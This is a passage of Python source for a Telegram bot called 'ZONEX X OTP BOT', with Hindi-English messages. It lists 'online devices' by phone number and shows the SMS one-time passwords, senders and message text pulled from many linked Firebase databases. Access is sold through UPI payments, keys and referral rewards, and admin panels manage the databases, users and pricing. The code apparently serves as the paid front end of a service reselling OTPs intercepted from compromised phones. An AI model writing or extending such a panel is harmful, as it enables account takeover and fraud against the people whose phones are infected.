        f"╭━━━━━━━━━━━━━━━━━━━━━━╮\n📊 <b>𝐒𝐘𝐒𝐓𝐄𝐌 𝐒𝐓𝐀𝐓𝐒</b>\n╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
        f"<b>Devices</b>\n  ├ 🟢 Online    <code>{count_online()}</code>\n  └ 📱 Total     <code>{count_total()}</code>\n\n"
        f"<b>Data</b>\n  ├ 🔑 OTPs      <code>{count_otps()}</code>\n  └ 🔥 Firebase  <code>{len(data['firebase_configs'])}</code> DB\n\n"
        f"<b>Users</b>\n  ├ 👥 Total     <code>{len(data['users'])}</code>\n  └ ✅ Active    <code>{active}</code>\n\n"
        f"<i>🕐 Last sync: {last_refresh}</i>"
    )

def txt_expired(name: str) -> str:
    rh = get_referral_hours()
    return (
        f"━━━━━━━━━━━━━━━━━━━━━━━\n⏰ <b>𝐀𝐂𝐂𝐄𝐒𝐒 𝐄𝐗𝐏𝐈𝐑𝐄𝐃</b>\n━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"😔 Arre <b>{name}</b>,\n   tumhara time khatam ho gaya!\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━\n💎 <b>𝐂𝐇𝐎𝐎𝐒𝐄 𝐘𝐎𝐔𝐑 𝐎𝐏𝐓𝐈𝐎𝐍</b>\n━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"💰 <b>𝐁𝐔𝐘 𝐊𝐄𝐘</b>\n   Plan kharido, turant access milega.\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━\n👥 <b>𝐑𝐄𝐅𝐄𝐑 & 𝐄𝐀𝐑𝐍</b>\n   Ek dost = FREE +{rh:.0f} hour access! 🎁\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━\n🔗 Refer link ke liye 👇\n   neeche button dabao!\n━━━━━━━━━━━━━━━━━━━━━━━"
    )

def get_referral_hours() -> float:
    return float(data.get("referral_hours", 1))

# ─── Keyboards ────────────────────────────────────────────────────────────────
def kb_main(uid: int) -> InlineKeyboardMarkup:
    rows = [
        [InlineKeyboardButton("📱 Online Devices", callback_data="online:0"), InlineKeyboardButton("📊 Statistics", callback_data="stats")],
        [InlineKeyboardButton("🔑 KEY SYSTEM", callback_data="user_panel"), InlineKeyboardButton("🔄 Refresh", callback_data="refresh")],
    ]
    if is_admin(uid): rows.append([InlineKeyboardButton("👑 Admin Panel", callback_data="admin")])
    return InlineKeyboardMarkup(rows)

def kb_back(page: str = "main_menu") -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton("🏠 Menu", callback_data=page), InlineKeyboardButton("🔄 Refresh", callback_data="refresh")]])

def kb_online(devices: list, page: int) -> InlineKeyboardMarkup:
    # Phone wale pehle, bina phone wale baad mein
    devices = sorted(
        devices,
        key=lambda x: (0 if (x[2].get("phone") or "—") != "—" else 1, str(x[2].get("phone") or ""))
    )
    start = page * DEVICES_PER_PAGE
    chunk = devices[start:start+DEVICES_PER_PAGE]
    rows  = []
    for i in range(0, len(chunk), 2):
        row = []
        for lb, did, info in chunk[i:i+2]:
            cnt  = len(otp_cache.get(lb, {}).get(did, []))
            ph   = info.get("phone", "—") or "—"
            if ph != "—":
                label = ph[-10:]
            else:
                # Phone na mile to device name / short id dikhao (sirf — mat dikhao)
                name = str(info.get("name") or did)[:12]
                label = name if name and name != "—" else (did[-8:] if did else "?")
            esc  = lb.replace(":", "_")
            row.append(InlineKeyboardButton(f"🟢 {label} [{cnt}🔑]", callback_data=f"dev:{esc}:{did}:{page}"))
        rows.append(row)
    nav, total = [], max(1, (len(devices) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    if page > 0:
        nav.append(InlineKeyboardButton("◀️", callback_data=f"online:{page-1}"))
    nav.append(InlineKeyboardButton(f"📄 {page+1}/{total}", callback_data=f"pgsel:{page}:{total}"))
    if start + DEVICES_PER_PAGE < len(devices):
        nav.append(InlineKeyboardButton("▶️", callback_data=f"online:{page+1}"))
    if nav:
        rows.append(nav)
    rows.append([
        InlineKeyboardButton("🏠 Menu", callback_data="main_menu"),
        InlineKeyboardButton("🔄 Refresh", callback_data="refresh")
    ])
    return InlineKeyboardMarkup(rows)

def kb_device(label: str, dev_id: str, page: int = 0) -> InlineKeyboardMarkup:
    esc = label.replace(":","_")
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("✅ Check OTP", callback_data=f"rfr:{esc}:{dev_id}:{page}"), InlineKeyboardButton("📩 All OTPs", callback_data=f"allotp:{esc}:{dev_id}:{page}")],
        [InlineKeyboardButton("◀️ Back", callback_data=f"online:{page}"), InlineKeyboardButton("🏠 Menu", callback_data="main_menu")],
    ])

def kb_user_panel() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔑 My Key", callback_data="my_key"), InlineKeyboardButton("💰 Buy Key", callback_data="buy")],
        [InlineKeyboardButton("👥 Refer & Earn", callback_data="refer"), InlineKeyboardButton("🏠 Menu", callback_data="main_menu")],
    ])

def kb_expired() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton("💰 Buy Key", callback_data="buy"), InlineKeyboardButton("👥 Refer & Earn", callback_data="refer")]])

def kb_plans_user() -> InlineKeyboardMarkup:
    plans = data.get("pricing_plans", [])
    rows = []
    for p in plans:
        h = p['hours']
        if h >= 720:   dur = f"{int(h//720)} Month"
        elif h >= 168: dur = f"{int(h//168)} Week"
        elif h >= 24:  dur = f"{int(h//24)} Din"
        else:          dur = f"{h}h"
        rows.append([InlineKeyboardButton(f"📦 {dur}  ·  {int(h)}h  ·  ₹{p['price']}", callback_data=f"buy_plan:{p['id']}")])
    rows.append([InlineKeyboardButton("◀️ KEY SYSTEM", callback_data="user_panel")])
    return InlineKeyboardMarkup(rows)

def kb_admin() -> InlineKeyboardMarkup:
    pending_count = sum(1 for p in data.get("pending_payments", {}).values() if p.get("status") == "pending")
    pend_label = f"📋 Payments ({pending_count})" if pending_count else "📋 Payments"
    maint = data.get("maintenance", False)
    maint_label = "🟢 Maintenance: OFF" if not maint else "🔴 Maintenance: ON"
    grp = data.get("group_alerts_enabled", True)
    grp_label = f"📢 Group Alerts: {'ON 🟢' if grp else 'OFF 🔴'}"
    
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔥 Firebase DBs", callback_data="adm_firebase"), InlineKeyboardButton("👥 Users", callback_data="adm_users")],
        [InlineKeyboardButton("💰 Pricing Plans", callback_data="adm_plans"), InlineKeyboardButton("📢 Broadcast", callback_data="adm_broadcast")],
        [InlineKeyboardButton("⏱ Time (Add/Ghata)", callback_data="adm_add_time"), InlineKeyboardButton("📊 Stats", callback_data="stats")],
        [InlineKeyboardButton("🎁 Refer Reward", callback_data="adm_refer_hours"), InlineKeyboardButton("💳 Set UPI", callback_data="adm_set_upi")],
        [InlineKeyboardButton("📸 Set QR Code", callback_data="adm_set_qr"), InlineKeyboardButton(pend_label, callback_data="adm_pending")],
        [InlineKeyboardButton("🚫 Ban / Unban", callback_data="adm_ban_list"), InlineKeyboardButton(maint_label, callback_data="adm_maintenance")],
        [InlineKeyboardButton(grp_label, callback_data="adm_toggle_group"), InlineKeyboardButton("🧪 Test Group", callback_data="adm_test_group")],
        [InlineKeyboardButton("🏠 Menu", callback_data="main_menu")],
    ])

def _fb_online_count(label: str) -> int:
    return sum(1 for d in device_cache.get(label, {}).values() if d.get("online"))

def _fb_total_count(label: str) -> int:
    return len(device_cache.get(label, {}))

def txt_firebase_panel() -> str:
    lines = [
        "🔥 <b>Firebase Management</b>", f"{'━'*28}",
        f"📊 DBs: <b>{len(data['firebase_configs'])}</b>  ·  🟢 Online: <b>{count_online()}</b>  ·  📱 Total: <b>{count_total()}</b>",
        f"🕐 Last Global Sync: <code>{last_refresh}</code>", f"{'─'*28}",
    ]
    for i, cfg in enumerate(data["firebase_configs"], 1):
        lb = cfg["label"]
        on_c, tot_c = _fb_online_count(lb), _fb_total_count(lb)
        key_txt = "🔑 Key" if cfg.get("key") else "🌐 Public"
        st = fb_conn_status.get(lb, "")
        st_icon = "🟢" if st == "ok" else ("🔴" if st in ("error", "auth", "timeout") else "⏳")
        lines.append(f"{i}. {st_icon} <b>{lb}</b>  [{key_txt}]\n   🟢 <code>{on_c}</code> online · 📱 <code>{tot_c}</code> total · 🕐 <code>{fb_last_sync.get(lb, '—')}</code>")
    return "\n".join(lines)

def kb_firebase() -> InlineKeyboardMarkup:
    rows = []
    for i, cfg in enumerate(data["firebase_configs"]):
        lb = cfg["label"]
        on_c, tot_c = _fb_online_count(lb), _fb_total_count(lb)
        st = fb_conn_status.get(lb, "")
        st_icon = "🟢" if st == "ok" else ("🔴" if st in ("error","auth","timeout") else "⏳")
        key_icon = "🔑" if cfg.get("key") else "🌐"
        rows.append([InlineKeyboardButton(f"{st_icon} {lb} {key_icon} · 🟢{on_c}/📱{tot_c}", callback_data="noop"), InlineKeyboardButton("🗑 Del", callback_data=f"fb_del:{i}")])
    rows.append([InlineKeyboardButton("➕ Add Firebase", callback_data="fb_add"), InlineKeyboardButton("📦 Bulk Add", callback_data="fb_bulk_add")])
    rows.append([InlineKeyboardButton("🔄 Refresh", callback_data="fb_refresh"), InlineKeyboardButton("◀️ Admin", callback_data="admin")])
    return InlineKeyboardMarkup(rows)

def kb_plans_admin() -> InlineKeyboardMarkup:
    rows = []
    for i, p in enumerate(data.get("pricing_plans",[])):
        rows.append([InlineKeyboardButton(f"📦 {p['label']} · {p['hours']}h · ₹{p['price']}", callback_data="noop"), InlineKeyboardButton("🗑", callback_data=f"plan_del:{i}")])
    rows.append([InlineKeyboardButton("➕ Add Plan", callback_data="plan_add"), InlineKeyboardButton("◀️ Admin", callback_data="admin")])
    return InlineKeyboardMarkup(rows)

# ─── Commands ────────────────────────────────────────────────────────────────
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    user, uid = update.effective_user, update.effective_user.id
    name, uname = user.first_name or "User", user.username or user.first_name

    ref_uid = None
    for arg in (ctx.args or []):
        if arg.startswith("ref_"):
            try:
                r = int(arg[4:])
                if r != uid: ref_uid = r
            except: pass

    if is_admin(uid):
        ensure_user(uid, uname, name)
        if not device_cache: asyncio.create_task(refresh_all(ctx.bot))
        await update.message.reply_text(txt_welcome_panel(name, uid), reply_markup=kb_main(uid), parse_mode="HTML")
        return ConversationHandler.END

    if is_banned(uid):
        await update.message.reply_text(f"🚫 <b>Access Denied</b>\n\nTumhara account ban kar diya gaya hai.\n<i>Admin se contact karo: {ADMIN_USERNAME}</i>", parse_mode="HTML")
        return ConversationHandler.END

    if data.get("maintenance", False):
        await update.message.reply_text(f"🔧 <b>Bot Maintenance Mode</b>\n{'━'*28}\n\n⚙️ Bot abhi maintenance mein hai.\nKuch der baad wapas aao! 🙏\n\n<i>Help ke liye contact karo: {ADMIN_USERNAME}</i>", parse_mode="HTML")
        return ConversationHandler.END

    ensure_user(uid, uname, name, referred_by=ref_uid)
    u = data["users"][str(uid)]

    all_joined, missing = await check_channels(ctx.bot, uid)
    if not all_joined:
        await update.message.reply_text(
            f"╭━━━━━━━━━━━━━━━━━━━━━━╮\n🤖  <b>𝐙𝐎𝐍𝐄𝐗 𝐗 𝐎𝐓𝐏 𝐁𝐎𝐓</b>\n╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
            f"👋 Welcome <b>{name}</b>!\n\n🔒 <b>𝐁𝐎𝐓 𝐀𝐂𝐂𝐄𝐒𝐒 𝐑𝐄𝐐𝐔𝐈𝐑𝐄𝐃</b>\n\nBot use karne ke liye pehle\n"
            f"yeh channels join karo 👇",
            parse_mode="HTML", reply_markup=kb_channels(missing)
        )
        return ConversationHandler.END

    if not u.get("channels_done"):
        add_hours(uid, WELCOME_HOURS)
        u["channels_done"], u["key_verified"] = True, False
        save_data(data)
        key = get_key(uid)

        if ref_uid and str(ref_uid) in data["users"]:
            rh = get_referral_hours()
            add_hours(ref_uid, rh)
            data["users"][str(ref_uid)]["referral_count"] = data["users"][str(ref_uid)].get("referral_count", 0) + 1
            save_data(data)
            try: await ctx.bot.send_message(ref_uid, f"╭━━━━━━━━━━━━━━━━━━━━━━╮\n🎉  <b>𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋 𝐁𝐎𝐍𝐔𝐒</b>\n╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n✅ Referral Joined Successfully!\n⏱️ Bonus Added › +{rh:.0f} hour", parse_mode="HTML")
            except: pass

        await update.message.reply_text(
            f"╭━━━━━━━━━━━━━━━━━━━━━━╮\n🎉 <b>𝐖𝐄𝐋𝐂𝐎𝐌𝐄 𝐓𝐎 𝐙𝐎𝐍𝐄𝐗 𝐎𝐓𝐏!</b>\n╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
            f"🎁 <b>{WELCOME_HOURS} 𝐇𝐎𝐔𝐑 𝐅𝐑𝐄𝐄 𝐀𝐂𝐂𝐄𝐒𝐒!</b>\n\n━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🗝 <b>𝐘𝐎𝐔𝐑 𝐏𝐄𝐑𝐌𝐀𝐍𝐄𝐍𝐓 𝐊𝐄𝐘:</b>\n\n<code>{key}</code>\n\n━━━━━━━━━━━━━━━━━━━━━━\n"
            f"👆 Copy Key & Send It Here\n⚡ Panel Opens Instantly!", parse_mode="HTML"
        )
        return WAIT_KEY

    if not u.get("key_verified"):
        key = get_key(uid)
        await update.message.reply_text(f"🗝 <b>Key Verification</b>\n{'━'*28}\n\nApni key copy karo aur yahan bhejo:\n\n<code>{key}</code>\n\n{'─'*28}\n<i>Key bhejne ke baad panel khul jaayega ⚡</i>", parse_mode="HTML")
        return WAIT_KEY

    if not has_access(uid):
        await update.message.reply_text(txt_expired(name), parse_mode="HTML", reply_markup=kb_expired())
        return ConversationHandler.END

    if not device_cache: await refresh_all(ctx.bot)
    await update.message.reply_text(txt_welcome_panel(name, uid), reply_markup=kb_main(uid), parse_mode="HTML")
    return ConversationHandler.END

async def handle_key_entry(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    text = update.message.text.strip()
    correct_key = get_key(uid)

    if text.upper() != correct_key.upper():
        await update.message.reply_text(f"❌ <b>Galat Key!</b>\n\nApni sahi key neeche se copy karke send karo:\n\n<code>{correct_key}</code>", parse_mode="HTML")
        return WAIT_KEY

    data["users"][str(uid)]["key_verified"] = True
    save_data(data)

    if not device_cache:
        await update.message.reply_text("⏳ Data load ho raha hai...", parse_mode="HTML")
        await refresh_all(ctx.bot)

    await update.message.reply_text(f"✅ <b>Key Verified!</b> Panel khul gaya 🎉\n{'━'*28}\n\n" + txt_welcome_panel(update.effective_user.first_name, uid), reply_markup=kb_main(uid), parse_mode="HTML")
    return ConversationHandler.END

# ─── Button Handler ───────────────────────────────────────────────────────────
async def button(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global last_refresh
    q, cb, uid = update.callback_query, update.callback_query.data, update.callback_query.from_user.id
    nm = q.from_user.first_name

    if not is_admin(uid) and is_banned(uid):
        return await q.answer("🚫 Tumhara account ban hai!", show_alert=True)

    if data.get("maintenance", False) and not is_admin(uid):
        return await q.answer("🔧 Bot maintenance mein hai! Baad mein aao.", show_alert=True)

    if cb == "check_join":
        all_joined, missing = await check_channels(ctx.bot, uid)
        if not all_joined:
            return await q.answer(f"❌ Abhi bhi join nahi kiya: {', '.join(missing)}", show_alert=True)
        u = data["users"].get(str(uid))
        if not u: ensure_user(uid, q.from_user.username or nm, nm); u = data["users"][str(uid)]

        ref_uid = u.get("referred_by")
        if not u.get("channels_done"):
            add_hours(uid, WELCOME_HOURS)
            u["channels_done"], u["key_verified"] = True, False
            save_data(data)
            key = get_key(uid)
            
            await q.edit_message_text(f"╭━━━━━━━━━━━━━━━━━━━━━━╮\n🎉 <b>𝐖𝐄𝐋𝐂𝐎𝐌𝐄 𝐓𝐎 𝐙𝐎𝐍𝐄𝐗 𝐎𝐓𝐏!</b>\n╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n🎁 <b>{WELCOME_HOURS} 𝐇𝐎𝐔𝐑 𝐅𝐑𝐄𝐄 𝐀𝐂𝐂𝐄𝐒𝐒!</b>\n\n━━━━━━━━━━━━━━━━━━━━━━\n🗝 <b>𝐘𝐎𝐔𝐑 𝐏𝐄𝐑𝐌𝐀𝐍𝐄𝐍𝐓 𝐊𝐄𝐘:</b>\n\n<code>{key}</code>\n\n━━━━━━━━━━━━━━━━━━━━━━\n👆 Copy Key & Send It Here\n⚡ Panel Opens Instantly!", parse_mode="HTML")
            ctx.user_data["waiting_key"] = True

            if ref_uid and str(ref_uid) in data["users"]:
                rh = get_referral_hours()
                add_hours(ref_uid, rh)
                data["users"][str(ref_uid)]["referral_count"] = data["users"][str(ref_uid)].get("referral_count", 0) + 1
                save_data(data)
                try: await ctx.bot.send_message(ref_uid, f"🎉 <b>REFERRAL BONUS</b>\n\n✅ Joined!\n⏱️ +{rh:.0f} hour added.", parse_mode="HTML")
                except: pass
        else:
            ctx.user_data["waiting_key"] = True
            key = get_key(uid)
            await q.edit_message_text(f"🗝 <b>Key Verification</b>\n{'━'*28}\n\nApni key copy karo aur yahan bhejo:\n\n<code>{key}</code>\n\n{'─'*28}\n<i>Key bhejne ke baad panel khul jaayega ⚡</i>", parse_mode="HTML")
        return

    await q.answer()

    if (not is_admin(uid) and not has_access(uid) and cb not in ("buy","refer","noop","check_join") and not cb.startswith("buy_plan:")):
        await q.edit_message_text(txt_expired(nm), parse_mode="HTML", reply_markup=kb_expired())
        return

    if cb == "main_menu":
        await q.edit_message_text(txt_welcome_panel(nm, uid), reply_markup=kb_main(uid), parse_mode="HTML")

    elif cb.startswith("pgsel:"):
        parts = cb.split(":"); cur_page = int(parts[1]) if len(parts) > 2 else 0; total = int(parts[2]) if len(parts) > 2 else int(parts[1])
        rows, row = [], []
        for p in range(total):
            row.append(InlineKeyboardButton(f"✅ {p+1}" if p == cur_page else str(p+1), callback_data=f"online:{p}"))
            if len(row) == 5: rows.append(row); row = []
        if row: rows.append(row)
        rows.append([InlineKeyboardButton("◀️ Back", callback_data=f"online:{cur_page}")])
        try: await q.edit_message_text(f"📄 <b>Page Select karo</b>", reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")
        except: pass

    elif cb.startswith("online:"):
        pg = int(cb.split(":")[1])
        try: await q.edit_message_text("╭━━━━━━━━━━━━━━━━━━━━━━╮\n 🔄 <b>𝐒𝐘𝐍𝐂𝐈𝐍𝐆 𝐀𝐋𝐋 𝐍𝐔𝐌𝐁𝐄𝐑𝐒...</b>\n╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n⏳ Please wait...", parse_mode="HTML")
        except: pass
            
        async def _safe_clients(cfg):
            try: await refresh_clients_only(cfg)
            except: fb_conn_status[cfg["label"]] = "error"
        await asyncio.gather(*[_safe_clients(cfg) for cfg in data["firebase_configs"]])
        last_refresh = now_dt().strftime("%H:%M:%S")

        devs = all_online()
        if not devs:
            await q.edit_message_text(f"╭━━━━━━━━━━━━━━━━━━━━━━╮\n   📱 <b>𝐎𝐍𝐋𝐈𝐍𝐄 𝐃𝐄𝐕𝐈𝐂𝐄𝐒</b>\n╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n🔴 <b>𝐍𝐎 𝐃𝐄𝐕𝐈𝐂𝐄 𝐎𝐍𝐋𝐈𝐍𝐄</b>\n\n━━━━━━━━━━━━━━━━━━━━━━━━\n\n📱 𝐓𝐎𝐓𝐀𝐋 › <code>{count_total()}</code>", reply_markup=kb_back(), parse_mode="HTML")
            return

        # Unique devices (duplicate phones removed)
        await q.edit_message_text(
            f"╭━━━━━━━━━━━━━━━━━━━━━━╮\n"
            f"   📱 <b>𝐎𝐍𝐋𝐈𝐍𝐄 𝐃𝐄𝐕𝐈𝐂𝐄𝐒</b>\n"
            f"╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
            f"🟢 <b>𝐀𝐂𝐓𝐈𝐕𝐄</b> › <b>{len(devs)} 𝐃𝐄𝐕𝐈𝐂𝐄𝐒</b>\n"
            f"🕐 <b>𝐒𝐘𝐍𝐂</b> › <code>{last_refresh}</code>\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"👇 <i>Neeche se device choose karo</i>",
            reply_markup=kb_online(devs, pg),
            parse_mode="HTML"
        )

    elif cb.startswith("dev:"):
        parts = cb.split(":", 3); lb = resolve_label(parts[1]); did = parts[2]; page = int(parts[3]) if len(parts) > 3 else 0
        try: await q.edit_message_text(txt_device_card(lb, did), reply_markup=kb_device(lb, did, page), parse_mode="HTML")
        except: pass

    elif cb.startswith("rfr:"):
        parts = cb.split(":", 3); lb = resolve_label(parts[1]); did = parts[2]; page = int(parts[3]) if len(parts) > 3 else 0
        cfg = next((c for c in data["firebase_configs"] if c["label"]==lb), None)
        devinfo = device_cache.get(lb, {}).get(did, {})

        try: await q.edit_message_text(txt_device_card(lb, did), reply_markup=kb_device(lb, did, page), parse_mode="HTML")
        except: pass

        pre_otps = otp_cache.get(lb, {}).get(did, [])
        pre_key = (pre_otps[0]["otp"], pre_otps[0]["sender"], pre_otps[0]["time"]) if pre_otps else None

        fresh_otps = list(pre_otps)
        if cfg:
            try:
                fetched, _, _ = await fetch_otps(cfg["url"], cfg.get("key",""), did)
                if fetched:
                    otp_cache.setdefault(lb, {})[did] = fetched[:10]
                    fresh_otps = fetched
            except Exception as fe: logger.warning(f"rfr fetch: {fe}")

        cutoff = now_dt() - timedelta(seconds=30)
        otp_to_show = None
        if fresh_otps:
            top = fresh_otps[0]
            top_key = (top["otp"], top["sender"], top["time"])
            top_dt = top.get("_dt")
            is_recent = (top_dt is not None and top_dt >= cutoff)
            is_new_otp = (top_key != pre_key)
            if is_recent or is_new_otp: otp_to_show = top

        if otp_to_show is None and cfg:
            known_key = (fresh_otps[0]["otp"], fresh_otps[0]["sender"], fresh_otps[0]["time"]) if fresh_otps else None
            deadline = asyncio.get_event_loop().time() + 30
            while asyncio.get_event_loop().time() < deadline:
                await asyncio.sleep(3)
                try: polled, _, _ = await fetch_otps(cfg["url"], cfg.get("key",""), did)
                except: polled = []
                if polled:
                    otp_cache.setdefault(lb, {})[did] = polled[:10]
                    top = polled[0]
                    if (top["otp"], top["sender"], top["time"]) != known_key:
                        otp_to_show = top
                        break

        if otp_to_show:
            try: await ctx.bot.send_message(uid, txt_otp_alert(lb, did, otp_to_show, devinfo), parse_mode="HTML")
            except: pass
            try: await q.edit_message_text(txt_device_card(lb, did), reply_markup=kb_device(lb, did, page), parse_mode="HTML")
            except: pass
        else:
            await q.answer("⚠️ Koi Nayi OTP Nahi Aayi!", show_alert=True)

    elif cb.startswith("allotp:"):
        parts = cb.split(":", 3); lb = resolve_label(parts[1]); did = parts[2]; page = int(parts[3]) if len(parts) > 3 else 0
        otps = otp_cache.get(lb, {}).get(did, [])
        if not otps: txt = f"📩 <b>OTPs</b> — <code>{did[:16]}</code>\n\n❌ Koi OTP nahi."
        else:
            lines = [f"📩 <b>All OTPs</b> — <code>{did[:16]}</code>\n{'─'*28}\n"]
            for i, e in enumerate(otps, 1):
                lines.append(f"\n<b>#{i}</b> 🔢 <code>{e['otp']}</code>\n   📤 {e['sender']}  ⏰ {e['time']}\n   💬 <i>{e['msg'][:80]}{'…' if len(e['msg'])>80 else ''}</i>")
            txt = "".join(lines)
        await q.edit_message_text(txt, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Back", callback_data=f"dev:{parts[1]}:{did}:{page}")]]), parse_mode="HTML")

    elif cb == "stats":
        await q.edit_message_text(txt_stats(), reply_markup=kb_back(), parse_mode="HTML")

    elif cb == "refresh":
        await q.edit_message_text("🔄 <b>Syncing...</b>", parse_mode="HTML")
        await refresh_all(ctx.bot)
        await q.edit_message_text(txt_welcome_panel(nm, uid), reply_markup=kb_main(uid), parse_mode="HTML")

    elif cb == "user_panel":
        if is_admin(uid): await q.edit_message_text(txt_welcome_panel(nm, uid), reply_markup=kb_main(uid), parse_mode="HTML")
        else: await q.edit_message_text(txt_user_panel(uid), reply_markup=kb_user_panel(), parse_mode="HTML")

    elif cb == "my_key":
        await q.edit_message_text(f"🔑 <b>Permanent Key</b>\n\n<code>{get_key(uid)}</code>\n\n⏱ <b>{time_left_detailed(uid)}</b>", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ My Panel", callback_data="user_panel")]]), parse_mode="HTML")

    elif cb == "buy":
        plans = data.get("pricing_plans", [])
        if not plans: return await q.edit_message_text(f"💰 Koi plan nahi hai.\n👑 Contact: {ADMIN_USERNAME}", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Back", callback_data="user_panel")]]))
        await q.edit_message_text(f"💰 <b>Buy Key — Plans</b>\n{'─'*28}\n\nNiche se apna plan choose karo 👇", reply_markup=kb_plans_user(), parse_mode="HTML")

    elif cb.startswith("buy_plan:"):
        plan = next((p for p in data.get("pricing_plans", []) if p["id"] == cb.split(":", 1)[1]), None)
        if not plan: return await q.answer("❌ Plan nahi mila!", show_alert=True)
        h, price = plan["hours"], plan["price"]
        dur = f"{int(h//720)} Month" if h >= 720 else (f"{int(h//168)} Week" if h >= 168 else (f"{int(h//24)} Din" if h >= 24 else f"{h}h"))
        detail_txt = f"📦 <b>{dur} Plan</b>\n{'─'*28}\n\n⏱ <b>Duration :</b> {int(h)} Hours\n💵 <b>Price    :</b> ₹{price}\n\n<b>Payment kaise karo?</b>\n1️⃣ UPI se ₹{price} bhejo\n2️⃣ Screenshot lo\n3️⃣ <b>Niche screenshot bhejo 👇</b>"
        kb_detail = InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Plans", callback_data="buy"), InlineKeyboardButton("🏠 Menu", callback_data="main_menu")]])
        ctx.user_data["awaiting_payment_screenshot"] = plan["id"]
        if data.get("qr_file_id"):
            try:
                await q.message.reply_photo(photo=data["qr_file_id"], caption=detail_txt, parse_mode="HTML", reply_markup=kb_detail)
                await q.message.delete()
            except: await q.edit_message_text(detail_txt, parse_mode="HTML", reply_markup=kb_detail)
        else: await q.edit_message_text(detail_txt, parse_mode="HTML", reply_markup=kb_detail)

    elif cb == "refer":
        link = f"https://t.me/{(await ctx.bot.get_me()).username}?start=ref_{uid}"
        refs = data["users"].get(str(uid), {}).get("referral_count", 0)
        rh = get_referral_hours()
        await q.edit_message_text(f"👥 <b>Refer & Earn</b>\n\nHar successful referral pe <b>+{rh:.0f} Hour</b> FREE!\n\n🔗 <b>Link:</b>\n<code>{link}</code>\n\n✅ Refers: <b>{refs}</b>", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ My Panel", callback_data="user_panel")]]), parse_mode="HTML")

    # Admin Panel Handlers
    elif cb == "admin" and is_admin(uid):
        active = sum(1 for s, u in data["users"].items() if has_access(int(s)))
        await q.edit_message_text(f"👑 <b>Admin Panel</b>\n{'─'*28}\n🟢 Online : <code>{count_online()}</code>   📱 Total  : <code>{count_total()}</code>\n🔑 OTPs   : <code>{count_otps()}</code>     👥 Users  : <code>{len(data['users'])}</code>\n✅ Active : <code>{active}</code>            🔥 DBs    : <code>{len(data['firebase_configs'])}</code>", reply_markup=kb_admin(), parse_mode="HTML")

    elif cb == "adm_toggle_group" and is_admin(uid):
        data["group_alerts_enabled"] = not data.get("group_alerts_enabled", True)
        save_data(data)
        await q.edit_message_text(f"✅ Group Alerts: {'ON' if data['group_alerts_enabled'] else 'OFF'}", reply_markup=kb_admin(), parse_mode="HTML")

    elif cb == "adm_test_group" and is_admin(uid):
        try:
            await ctx.bot.send_message(chat_id=TARGET_GROUP_ID, text="🧪 <b>ZONEX X OTP</b>\n\nTest alert successful!", parse_mode="HTML")
            await q.answer("✅ Test message sent to group!", show_alert=True)
        except Exception as e:
            await q.answer(f"❌ Failed: {e}", show_alert=True)

    elif cb == "adm_firebase" and is_admin(uid):
        try: await q.edit_message_text(txt_firebase_panel(), reply_markup=kb_firebase(), parse_mode="HTML")
        except: await q.answer("❌ Error loading panel", show_alert=True)

    elif cb.startswith("fb_del:"):
        if not is_admin(uid): return
        idx = int(cb.split(":")[1])
        if len(data["firebase_configs"]) <= 1: return await q.answer("❌ Kam se kam ek Firebase rakhna zaroori hai!", show_alert=True)
        cfg = data["firebase_configs"][idx]
        await q.edit_message_text(f"⚠️ <b>Delete Firebase?</b>\n\n📝 {cfg['label']}\n🌐 <code>{cfg['url']}</code>\n\n<b>Sure?</b>", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("✅ Delete", callback_data=f"fb_del_ok:{idx}")], [InlineKeyboardButton("❌ Cancel", callback_data="fb_del_cancel")]]))

    elif cb.startswith("fb_del_ok:"):
        if not is_admin(uid): return
        idx = int(cb.split(":")[1])
        if idx < len(data["firebase_configs"]):
            removed = data["firebase_configs"].pop(idx)
            save_data(data)
            lb = removed["label"]
            device_cache.pop(lb, None); otp_cache.pop(lb, None); fb_last_sync.pop(lb, None); fb_conn_status.pop(lb, None)
            await q.edit_message_text(f"✅ <b>Deleted!</b>\n📝 {lb}", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔥 Firebase List", callback_data="adm_firebase")]]))

    elif cb == "fb_del_cancel":
        if is_admin(uid): await q.edit_message_text(txt_firebase_panel(), reply_markup=kb_firebase(), parse_mode="HTML")

    elif cb == "fb_refresh":
        if is_admin(uid):
            await q.edit_message_text("🔄 <b>Refreshing...</b>", parse_mode="HTML")
            await refresh_all(ctx.bot)
            await q.edit_message_text(txt_firebase_panel(), reply_markup=kb_firebase(), parse_mode="HTML")

    elif cb == "fb_add":
        if is_admin(uid):
